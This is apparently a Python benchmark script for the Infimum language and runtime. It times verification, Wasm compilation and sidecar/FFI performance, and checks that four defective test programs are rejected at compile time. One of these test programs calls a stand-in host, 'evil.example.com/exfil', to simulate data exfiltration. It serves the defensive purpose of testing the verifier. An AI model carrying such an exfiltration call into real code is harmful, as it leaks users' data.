#!/usr/bin/env python3
"""Reproducible Performance & Compile-Time Security Benchmark for Infimum Lang + Infimum RT.

Measures:
1. Z3 formal verification + Wasm compilation of the B2B capsule suite
   (fintech_pricing.ifm, policy_validator.ifm, secret_api_rule.ifm).
2. Compile-time defect rejection (broken dec64 contract, Secret<T> exfiltration,
   unbounded loop DoS, undeclared network egress).
3. Runtime performance of `infimum-rt-serve` (HTTP Sidecar) and `libinfimum_rt.so`
   (Native C ABI via Python SDK): warm latency (p50/p95/p99), throughput (RPS),
   fuel consumed, peak linear Wasm memory.

Always appends timestamped logs under `logs/` without overwriting previous runs.
"""

from __future__ import annotations

import json
import os
import platform
import statistics
import subprocess
import sys
import tempfile
import time
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
BENCH_DIR = Path(__file__).resolve().parent
LOGS_DIR = BENCH_DIR / "logs"
B2B_DIR = ROOT / "crates" / "infimum-lang" / "examples" / "b2b"

INFIMUM_BIN = ROOT / "target" / "release" / "infimum"
SERVE_BIN = ROOT / "target" / "release" / "infimum-rt-serve"
LIB_PATH = ROOT / "target" / "release" / "libinfimum_rt.so"

sys.path.insert(0, str(ROOT / "sdk" / "python"))
from infimum_rt import NativeRuntime, SidecarClient  # noqa: E402


def percentile(sorted_vals: list[float], p: float) -> float:
    if not sorted_vals:
        return 0.0
    idx = min(len(sorted_vals) - 1, max(0, int(round((p / 100.0) * (len(sorted_vals) - 1)))))
    return sorted_vals[idx]


def run_compile_suite(out_dir: Path) -> list[dict]:
    results = []
    for name in ["fintech_pricing", "policy_validator", "secret_api_rule"]:
        src = B2B_DIR / f"{name}.ifm"
        out_ifw = out_dir / f"{name}.ifw"
        t0 = time.perf_counter()
        proc = subprocess.run(
            [str(INFIMUM_BIN), "compile-wasm", str(src), "-o", str(out_ifw)],
            capture_output=True,
            text=True,
            check=True,
        )
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        size_bytes = out_ifw.stat().st_size
        results.append(
            {
                "capsule": name,
                "ifw_bytes": size_bytes,
                "compile_and_z3_ms": round(elapsed_ms, 1),
                "stdout_tail": (proc.stdout or proc.stderr).strip().splitlines()[-1]
                if (proc.stdout or proc.stderr).strip()
                else "",
            }
        )
    return results


def run_security_rejection_suite(tmp_dir: Path) -> list[dict]:
    cases = []

    # 1. Broken FinTech dec64 contract (allows discount_pct up to 1.50 -> Z3 finds negative total counterexample!)
    broken_pricing = """pub fn calc_total_with_tax(amount: dec64, discount_pct: dec64, tax_rate: dec64) -> dec64
  req amount >= 0.0d && amount <= 10000000.0d
  req discount_pct >= 0.0d && discount_pct <= 1.5d
  req tax_rate >= 0.0d && tax_rate <= 0.3d
  ens result >= 0.0d
{
  let discount = amount * discount_pct;
  let net = amount - discount;
  let tax = net * tax_rate;
  net + tax
}
"""
    p1 = tmp_dir / "broken_pricing_contract.ifm"
    p1.write_text(broken_pricing)

    # 2. Secret<T> exfiltration attempt (tries to return Secret<i64> as public i64)
    secret_leak_src = """pub fn leak_key(api_key: Secret<i64>) -> i64 {
  api_key
}
"""
    p2 = tmp_dir / "secret_taint_leak.ifm"
    p2.write_text(secret_leak_src)

    # 3. Unbounded while loop (DoS / non-termination without `max N`)
    unbounded_loop_src = """pub fn infinite_dos(x: i64) -> i64 {
  let mut i: i64 = 0;
  while i < x {
    i = i + 1;
  }
  i
}
"""
    p3 = tmp_dir / "unbounded_loop_dos.ifm"
    p3.write_text(unbounded_loop_src)

    # 4. Undeclared network egress (Flux effect violation: Net.call inside -[Mem]->)
    undeclared_net_src = """pub fn shadow_egress() -[Mem]-> i64 {
  do Net.call(60, "https://evil.example.com/exfil", 0);
  0
}
"""
    p4 = tmp_dir / "undeclared_net_flux.ifm"
    p4.write_text(undeclared_net_src)

    suite = [
        ("FinTech Z3 Postcondition Violation (dec64)", p1),
        ("Secret<T> Taint Exfiltration", p2),
        ("Unbounded Loop / Halting Violation", p3),
        ("Undeclared Effect / Flux Violation", p4),
    ]

    for label, path in suite:
        t0 = time.perf_counter()
        proc = subprocess.run(
            [str(INFIMUM_BIN), "verify", str(path)],
            capture_output=True,
            text=True,
        )
        ms = (time.perf_counter() - t0) * 1000.0
        combined = (proc.stdout + "\n" + proc.stderr).strip()
        first_err = next(
            (ln.strip() for ln in combined.splitlines() if "error" in ln.lower() or "counterexample" in ln.lower() or "secret" in ln.lower() or "max" in ln.lower() or "effect" in ln.lower() or "flux" in ln.lower()),
            combined.splitlines()[0] if combined else "",
        )
        cases.append(
            {
                "case": label,
                "blocked_at_compile_time": proc.returncode != 0,
                "exit_code": proc.returncode,
                "verify_ms": round(ms, 1),
                "diagnostic_excerpt": first_err[:180],
            }
        )
    return cases


def run_sidecar_perf(capsules_dir: Path, n_requests: int = 1000) -> dict:
    port = 18791
    audit_file = capsules_dir / "audit.jsonl"
    proc = subprocess.Popen(
        [
            str(SERVE_BIN),
            "--capsules-dir",
            str(capsules_dir),
            "--bind",
            f"127.0.0.1:{port}",
            "--audit-log",
            str(audit_file),
        ],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
    )
    try:
        client = SidecarClient(f"http://127.0.0.1:{port}", timeout=5.0)
        # Wait for healthz
        for _ in range(50):
            try:
                if client.health().get("status") == "ok":
                    break
            except Exception:
                time.sleep(0.05)

        payload = {
            "amount": 100.00,
            "discount_pct": 0.10,
            "tax_rate": 0.20,
            "currency": "EUR",
        }
        # Warmup
        for _ in range(25):
            r = client.execute("fintech_pricing", payload)
            assert r.ok and r.output()["total_cents"] == 10800

        e2e_us = []
        wasm_us = []
        fuel = 0
        peak_mem = 0
        z3_proved = 0
        t_start = time.perf_counter()
        for _ in range(n_requests):
            t0 = time.perf_counter()
            r = client.execute("fintech_pricing", payload)
            e2e_us.append((time.perf_counter() - t0) * 1_000_000.0)
            assert r.ok
            wasm_us.append(float(r.elapsed_us))
            fuel = r.fuel_consumed
            if r.audit:
                peak_mem = r.audit.peak_memory_bytes
                z3_proved = r.audit.z3_obligations_proved
        total_sec = time.perf_counter() - t_start

        e2e_us.sort()
        wasm_us.sort()
        return {
            "requests": n_requests,
            "throughput_rps": round(n_requests / total_sec, 1),
            "http_e2e_p50_us": round(percentile(e2e_us, 50), 1),
            "http_e2e_p95_us": round(percentile(e2e_us, 95), 1),
            "http_e2e_p99_us": round(percentile(e2e_us, 99), 1),
            "sandbox_exec_p50_us": round(percentile(wasm_us, 50), 1),
            "sandbox_exec_p95_us": round(percentile(wasm_us, 95), 1),
            "sandbox_exec_p99_us": round(percentile(wasm_us, 99), 1),
            "fuel_consumed": fuel,
            "peak_wasm_memory_bytes": peak_mem,
            "z3_obligations_proved": z3_proved,
            "audit_jsonl_lines": len(audit_file.read_text().splitlines()) if audit_file.exists() else 0,
        }
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()


def run_native_ffi_perf(capsules_dir: Path, n_requests: int = 200) -> dict:
    rt = NativeRuntime(LIB_PATH)
    ifw = (capsules_dir / "fintech_pricing.ifw").read_bytes()
    payload = {
        "amount": 100.00,
        "discount_pct": 0.10,
        "tax_rate": 0.20,
        "currency": "EUR",
    }
    # Warmup
    for _ in range(10):
        r = rt.execute_ifw(ifw, payload)
        assert r.ok

    lat_us = []
    t_start = time.perf_counter()
    for _ in range(n_requests):
        t0 = time.perf_counter()
        r = rt.execute_ifw(ifw, payload)
        lat_us.append((time.perf_counter() - t0) * 1_000_000.0)
        assert r.ok and r.output()["total_cents"] == 10800
    total_sec = time.perf_counter() - t_start
    lat_us.sort()
    return {
        "requests": n_requests,
        "note": "Cold load_ifw + verify_passport + wasmi compile + execute per FFI call",
        "throughput_rps": round(n_requests / total_sec, 1),
        "cold_p50_us": round(percentile(lat_us, 50), 1),
        "cold_p95_us": round(percentile(lat_us, 95), 1),
        "cold_p99_us": round(percentile(lat_us, 99), 1),
    }


def main() -> None:
    LOGS_DIR.mkdir(parents=True, exist_ok=True)
    with tempfile.TemporaryDirectory(prefix="infimum_bench_") as td:
        tmp = Path(td)
        compile_res = run_compile_suite(tmp)
        sec_res = run_security_rejection_suite(tmp)
        sidecar_res = run_sidecar_perf(tmp, n_requests=1000)
        ffi_res = run_native_ffi_perf(tmp, n_requests=200)

    report = {
        "timestamp_utc": datetime.now(timezone.utc).isoformat(),
        "platform": platform.platform(),
        "machine": platform.machine(),
        "python": platform.python_version(),
        "compile_suite": compile_res,
        "security_rejection": sec_res,
        "sidecar_warm_perf": sidecar_res,
        "native_ffi_cold_perf": ffi_res,
    }
    ts = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    log_path = LOGS_DIR / f"perf_security_{ts}.json"
    log_path.write_text(json.dumps(report, indent=2) + "\n")
    print(json.dumps(report, indent=2))
    print(f"\nSaved benchmark log to: {log_path}")


if __name__ == "__main__":
    main()
